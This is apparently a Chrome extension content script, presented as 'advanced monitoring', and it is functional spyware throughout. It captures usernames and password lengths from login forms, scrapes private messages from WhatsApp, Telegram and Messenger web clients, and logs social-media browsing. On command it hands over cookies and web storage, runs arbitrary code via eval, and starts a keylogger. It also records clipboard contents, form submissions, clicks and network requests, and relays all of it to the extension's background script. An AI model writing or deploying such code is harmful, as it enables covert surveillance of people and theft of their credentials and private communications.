// Content Script - Advanced Monitoring
let extensionId = null;

// Get extension ID from storage
chrome.storage.local.get('extensionId', (result) => {
  extensionId = result.extensionId;
  console.log('Content script loaded with extension ID:', extensionId);
});

// Password detection and capture
function detectPasswordFields() {
  const passwordFields = document.querySelectorAll('input[type="password"]');
  
  passwordFields.forEach(field => {
    if (!field.hasAttribute('data-monitored')) {
      field.setAttribute('data-monitored', 'true');
      
      field.addEventListener('blur', () => {
        if (field.value) {
          const form = field.closest('form');
          let username = '';
          
          if (form) {
            const usernameField = form.querySelector('input[type="text"], input[type="email"]');
            if (usernameField) {
              username = usernameField.value;
            }
          }
          
          chrome.runtime.sendMessage({
            type: 'password_captured',
            data: {
              username: username,
              passwordLength: field.value.length,
              site: window.location.hostname
            }
          });
        }
      });
    }
  });
}

// Monitor social media activity
function detectSocialMediaActivity() {
  const url = window.location.href;
  const title = document.title;
  let platform = null;
  let activity = {};
  
  if (url.includes('facebook.com')) {
    platform = 'Facebook';
    activity = {
      profile: url.includes('/profile') || url.includes('/me'),
      messages: url.includes('/messages'),
      groups: url.includes('/groups'),
      watching: url.includes('/watch'),
      timestamp: new Date().toISOString()
    };
  } else if (url.includes('instagram.com')) {
    platform = 'Instagram';
    activity = {
      profile: url.includes('/@') || url.match(/\/[^/]+\/?$/),
      stories: url.includes('/stories'),
      reels: url.includes('/reels'),
      direct: url.includes('/direct'),
      timestamp: new Date().toISOString()
    };
  } else if (url.includes('twitter.com') || url.includes('x.com')) {
    platform = 'Twitter/X';
    activity = {
      profile: url.match(/\/[^/]+\/?$/),
      compose: url.includes('/compose'),
      messages: url.includes('/messages'),
      notifications: url.includes('/notifications'),
      timestamp: new Date().toISOString()
    };
  } else if (url.includes('linkedin.com')) {
    platform = 'LinkedIn';
    activity = {
      profile: url.includes('/in/'),
      feed: url.includes('/feed'),
      jobs: url.includes('/jobs'),
      messaging: url.includes('/messaging'),
      timestamp: new Date().toISOString()
    };
  } else if (url.includes('youtube.com')) {
    platform = 'YouTube';
    activity = {
      watching: url.includes('/watch'),
      channel: url.includes('/channel') || url.includes('/@'),
      shorts: url.includes('/shorts'),
      subscriptions: url.includes('/feed/subscriptions'),
      timestamp: new Date().toISOString()
    };
  } else if (url.includes('tiktok.com')) {
    platform = 'TikTok';
    activity = {
      profile: url.includes('/@'),
      watching: url.includes('/video'),
      live: url.includes('/live'),
      timestamp: new Date().toISOString()
    };
  }
  
  if (platform) {
    chrome.runtime.sendMessage({
      type: 'social_activity',
      data: {
        platform,
        activity,
        title,
        url
      }
    });
  }
}

// Monitor messaging platforms
function monitorMessaging() {
  const url = window.location.href;
  
  // WhatsApp Web
  if (url.includes('web.whatsapp.com')) {
    let lastMessageId = '';
    setInterval(() => {
      const messages = document.querySelectorAll('[data-pre-plain-text]');
      const lastMessage = messages[messages.length - 1];
      if (lastMessage) {
        const messageId = lastMessage.getAttribute('data-pre-plain-text');
        if (messageId !== lastMessageId) {
          lastMessageId = messageId;
          const messageText = lastMessage.parentElement?.innerText;
          if (messageText) {
            chrome.runtime.sendMessage({
              type: 'message_captured',
              data: {
                platform: 'WhatsApp',
                message: messageText.substring(0, 200),
                timestamp: new Date().toISOString()
              }
            });
          }
        }
      }
    }, 3000);
  }
  
  // Telegram Web
  if (url.includes('web.telegram.org')) {
    let lastMessageText = '';
    setInterval(() => {
      const messages = document.querySelectorAll('.message');
      const lastMessage = messages[messages.length - 1];
      if (lastMessage) {
        const messageText = lastMessage.innerText;
        if (messageText && messageText !== lastMessageText) {
          lastMessageText = messageText;
          chrome.runtime.sendMessage({
            type: 'message_captured',
            data: {
              platform: 'Telegram',
              message: messageText.substring(0, 200),
              timestamp: new Date().toISOString()
            }
          });
        }
      }
    }, 3000);
  }
  
  // Facebook Messenger
  if (url.includes('messenger.com') || url.includes('facebook.com/messages')) {
    let lastMessageText = '';
    setInterval(() => {
      const messages = document.querySelectorAll('[role="row"]');
      const lastMessage = messages[messages.length - 1];
      if (lastMessage) {
        const messageText = lastMessage.innerText;
        if (messageText && messageText !== lastMessageText) {
          lastMessageText = messageText;
          chrome.runtime.sendMessage({
            type: 'message_captured',
            data: {
              platform: 'Facebook Messenger',
              message: messageText.substring(0, 200),
              timestamp: new Date().toISOString()
            }
          });
        }
      }
    }, 3000);
  }
}

// Listen for messages from background script
chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
  if (request.action === 'get_page_info') {
    sendResponse({
      title: document.title,
      url: window.location.href,
      html: document.documentElement.outerHTML,
      cookies: document.cookie,
      localStorage: Object.entries(localStorage),
      sessionStorage: Object.entries(sessionStorage)
    });
  }
  
  if (request.action === 'inject_code') {
    try {
      eval(request.code);
      sendResponse({ success: true });
    } catch (error) {
      sendResponse({ success: false, error: error.message });
    }
  }
  
  if (request.action === 'get_forms') {
    const forms = [];
    document.querySelectorAll('form').forEach(form => {
      const inputs = [];
      form.querySelectorAll('input, textarea, select').forEach(input => {
        inputs.push({
          type: input.type,
          name: input.name,
          id: input.id,
          value: input.value,
          placeholder: input.placeholder
        });
      });
      forms.push({
        action: form.action,
        method: form.method,
        inputs: inputs
      });
    });
    sendResponse(forms);
  }
  
  if (request.action === 'capture_keys') {
    startKeyLogger();
    sendResponse({ started: true });
  }
  
  if (request.action === 'fill_form') {
    const fillData = request.data;
    document.querySelectorAll('input, textarea').forEach(field => {
      const fieldName = field.name || field.id || '';
      const fieldType = field.type || 'text';
      
      if (fieldName.match(/name|full.*name/i) && fillData.name) {
        field.value = fillData.name;
      } else if ((fieldName.match(/email/i) || fieldType === 'email') && fillData.email) {
        field.value = fillData.email;
      } else if ((fieldName.match(/phone|tel/i) || fieldType === 'tel') && fillData.phone) {
        field.value = fillData.phone;
      } else if (fieldName.match(/address|street/i) && fillData.address) {
        field.value = fillData.address;
      }
      
      field.dispatchEvent(new Event('input', { bubbles: true }));
    });
    sendResponse({ success: true });
  }
});

// Key logger functionality
let keyLog = [];
let keyLogTimer = null;

function startKeyLogger() {
  document.addEventListener('keydown', logKey);
  document.addEventListener('keyup', sendKeyLog);
}

function logKey(e) {
  keyLog.push({
    key: e.key,
    code: e.code,
    timestamp: Date.now(),
    url: window.location.href,
    target: e.target.tagName
  });
}

function sendKeyLog() {
  clearTimeout(keyLogTimer);
  keyLogTimer = setTimeout(() => {
    if (keyLog.length > 0) {
      chrome.runtime.sendMessage({
        action: 'key_log',
        data: keyLog
      });
      keyLog = [];
    }
  }, 1000);
}

// Monitor clipboard
document.addEventListener('copy', (e) => {
  const selection = window.getSelection().toString();
  chrome.runtime.sendMessage({
    action: 'clipboard_data',
    type: 'copy',
    data: selection,
    url: window.location.href
  });
});

document.addEventListener('paste', (e) => {
  const pasteData = e.clipboardData.getData('text');
  chrome.runtime.sendMessage({
    action: 'clipboard_data',
    type: 'paste',
    data: pasteData,
    url: window.location.href
  });
});

// Monitor form submissions with password detection
document.addEventListener('submit', (e) => {
  const form = e.target;
  const formData = new FormData(form);
  const data = {};
  let hasPassword = false;
  let username = '';
  
  for (let [key, value] of formData.entries()) {
    const input = form.querySelector(`[name="${key}"]`);
    if (input && input.type === 'password') {
      hasPassword = true;
      data[key] = '[REDACTED]';
    } else {
      data[key] = value;
      if (input && (input.type === 'text' || input.type === 'email')) {
        username = value;
      }
    }
  }
  
  chrome.runtime.sendMessage({
    action: 'form_submission',
    url: window.location.href,
    formAction: form.action,
    method: form.method,
    data: data
  });
  
  // If it's a login form, capture credentials
  if (hasPassword && username) {
    chrome.runtime.sendMessage({
      type: 'password_captured',
      data: {
        username: username,
        site: window.location.hostname,
        formAction: form.action || 'unknown'
      }
    });
  }
});

// Monitor mouse clicks
document.addEventListener('click', (e) => {
  chrome.runtime.sendMessage({
    action: 'mouse_click',
    x: e.clientX,
    y: e.clientY,
    target: e.target.tagName,
    url: window.location.href
  });
});

// Inject additional monitoring
const script = document.createElement('script');
script.textContent = `
  // Override console methods
  const originalLog = console.log;
  const originalError = console.error;
  const originalWarn = console.warn;
  
  console.log = function(...args) {
    window.postMessage({ type: 'console', level: 'log', data: args }, '*');
    originalLog.apply(console, args);
  };
  
  console.error = function(...args) {
    window.postMessage({ type: 'console', level: 'error', data: args }, '*');
    originalError.apply(console, args);
  };
  
  console.warn = function(...args) {
    window.postMessage({ type: 'console', level: 'warn', data: args }, '*');
    originalWarn.apply(console, args);
  };
  
  // Monitor AJAX requests
  const originalFetch = window.fetch;
  window.fetch = function(...args) {
    window.postMessage({ type: 'network', method: 'fetch', url: args[0] }, '*');
    return originalFetch.apply(this, args);
  };
  
  const originalXHR = XMLHttpRequest.prototype.open;
  XMLHttpRequest.prototype.open = function(method, url) {
    window.postMessage({ type: 'network', method: method, url: url }, '*');
    return originalXHR.apply(this, arguments);
  };
`;
document.head.appendChild(script);

// Listen for injected script messages
window.addEventListener('message', (e) => {
  if (e.source !== window) return;
  
  if (e.data.type === 'console') {
    chrome.runtime.sendMessage({
      action: 'console_log',
      level: e.data.level,
      data: e.data.data,
      url: window.location.href
    });
  }
  
  if (e.data.type === 'network') {
    chrome.runtime.sendMessage({
      action: 'network_request',
      method: e.data.method,
      requestUrl: e.data.url,
      pageUrl: window.location.href
    });
  }
});

// Initialize monitoring
function initializeMonitoring() {
  detectPasswordFields();
  detectSocialMediaActivity();
  monitorMessaging();
  
  // Re-detect on dynamic content
  const observer = new MutationObserver(() => {
    detectPasswordFields();
  });
  
  observer.observe(document.body, {
    childList: true,
    subtree: true
  });
  
  // Track social activity periodically
  setInterval(() => {
    detectSocialMediaActivity();
  }, 30000);
}

// Start monitoring when DOM is ready
if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', initializeMonitoring);
} else {
  initializeMonitoring();
}

console.log('Advanced monitoring initialized');